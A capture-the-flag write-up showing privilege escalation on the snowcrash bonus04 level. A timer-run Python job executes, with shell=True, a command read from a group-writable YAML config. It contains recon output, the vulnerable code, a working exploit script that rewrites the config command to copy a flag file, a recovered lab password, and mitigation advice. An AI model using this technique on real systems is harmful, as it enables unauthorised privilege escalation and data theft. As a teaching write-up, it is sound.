# bonus04 — group-writable YAML config → `subprocess.run(shell=True)` as flagbonus04

## 1. Summary

| | |
|---|---|
| **Target** | `/opt/snowcrash/bonus04/juanita.py` — run by `juanita.timer` → `juanita.service` (`Type=oneshot`, `User=flagbonus04`) every 60 s |
| **Attack surface** | `/etc/juanita/config.yaml` — `-rw-rw-r-- root:juanita_grp` (**group-writable**); `bonus04` is in `juanita_grp` |
| **Class** | Untrusted configuration → shell command execution (`subprocess.run(command, shell=True)`) |
| **Executed as** | `flagbonus04` (the timer's service user) |
| **Credential recovered** | `oo0eoaiia5ei8oo9xasah2ihu` (password for `bonus05`) |

The bonus04 README hint is:

```
Juanita understood things others didn't bother to read.
```

"others didn't bother to read" = the config file nobody audits. Whatever you
put in `services.executor.command` is read and run, verbatim, as `flagbonus04`.

## 2. Recon

```
$ cat ~/README
Juanita understood things others didn't bother to read.

$ id
uid=3004(bonus04) gid=3004(bonus04) groups=3004(bonus04),1001(levelgroup),4011(juanita_grp)

$ ls -la /opt/snowcrash/bonus04/
-rwxr-xr-x 1 root root 7606 Jun  9  2026 juanita.py        # world-readable source

$ systemctl cat juanita.service juanita.timer
# juanita.service
[Service]
Type=oneshot
User=flagbonus04
Group=flagbonus04
ExecStart=/usr/bin/python3 /opt/snowcrash/bonus04/juanita.py
# juanita.timer
[Timer]
OnBootSec=10s
OnUnitActiveSec=60s          # fires every 60 s

$ stat -c '%A %U:%G' /etc/juanita/config.yaml
-rw-rw-r-- root:juanita_grp                   # group-writable, we're in juanita_grp
```

## 3. What the program does

`juanita.py` (read directly — it is `0755 root`) loads the YAML config,
validates it, resolves a service order, then runs the executor command:

```python
def _run_with_retry(command, timeout, attempts, backoff):
    ...
    result = subprocess.run(
        command,
        shell=True,              # <-- the whole string goes to /bin/sh -c
        timeout=timeout,
        capture_output=True,
        text=True,
    )

def run_once(config_path):
    cfg = yaml.safe_load(open(config_path))
    ...
    executor_cfg = cfg["services"]["executor"]
    command      = executor_cfg["command"]           # taken straight from the file
    ...
    result = _run_with_retry(command, timeout, attempts, backoff)
```

`_validate_config` only checks that `metadata`, `services`, `defaults` and a
non-empty `services.executor.command` exist — it never restricts the command.
The shipped config runs a harmless placeholder:

```yaml
services:
  executor:
    <<: *executor_defaults
    command: "/bin/true"
```

`yaml.safe_load` is used (so no YAML object-injection), but that does not
matter: the `command` string is handed to `shell=True`, which is the injection.
Output is logged to `/var/log/juanita/juanita.log` (owned `flagbonus04`, not
readable by us), so the payload must write the secret somewhere world-readable.

## 4. The bug

A privileged periodic job executes, as `flagbonus04`, a shell command string
taken verbatim from a **group-writable** config file. Any member of
`juanita_grp` (which includes `bonus04`) can rewrite the `command:` value and
have it run with the service's privileges on the next 60-second tick.

## 5. Exploit

The directory `/etc/juanita` is **not** writable (only the file is), so
`sed -i` fails (it needs to create a temp file in the dir). Edit a copy and
overwrite the file in place with `cp` (truncate — allowed with file write
permission):

```bash
CFG=/etc/juanita/config.yaml
cp "$CFG" /tmp/j.orig; cp "$CFG" /tmp/j.new          # keep a backup, work on a copy
PAYLOAD='cp /home/flagbonus04/.flag /tmp/j4out 2>/tmp/j4err; chmod 644 /tmp/j4out /tmp/j4err'
sed -i "s#^    command: \"/bin/true\"#    command: \"$PAYLOAD\"#" /tmp/j.new
cp /tmp/j.new "$CFG"                                 # overwrite in place
sleep 75                                             # wait one timer tick
cat /tmp/j4out                                       # flag (written by flagbonus04)
cp /tmp/j.orig "$CFG"                                # restore the config
```

## 6. Proof of execution

```
$ grep -n 'command:' /etc/juanita/config.yaml
103:    command: "cp /home/flagbonus04/.flag /tmp/j4out 2>/tmp/j4err; chmod 644 /tmp/j4out /tmp/j4err"

# after the next juanita.timer tick (~20 s later):
$ ls -la /tmp/j4out; cat /tmp/j4out
-rw-r--r-- 1 flagbonus04 flagbonus04 26 Dec 10 10:55 /tmp/j4out
oo0eoaiia5ei8oo9xasah2ihu

$ ssh -p 4242 bonus05@127.0.0.1          # password = oo0eoaiia5ei8oo9xasah2ihu
bonus05@snowcrash:~$ id
uid=3005(bonus05) gid=3005(bonus05) groups=3005(bonus05),1001(levelgroup)
```

`/tmp/j4out` is owned by `flagbonus04` — proof the service, not we, read the
secret. The config was restored to `command: "/bin/true"` afterwards.

## 7. Root cause and mitigation

- **Root cause:** a privileged executor reads its command from a file writable
  by unprivileged users and runs it with `shell=True`. `safe_load` guards the
  parser but not the *use* of the parsed value — the command is still executed.
- **Mitigation:** the config must be root-owned and not group/world-writable
  (`0644 root:root`); never pass config-derived strings to `shell=True` — use
  an allow-list of fixed commands with argument vectors (`shell=False`);
  validate that `command` is one of a known set rather than free-form text.
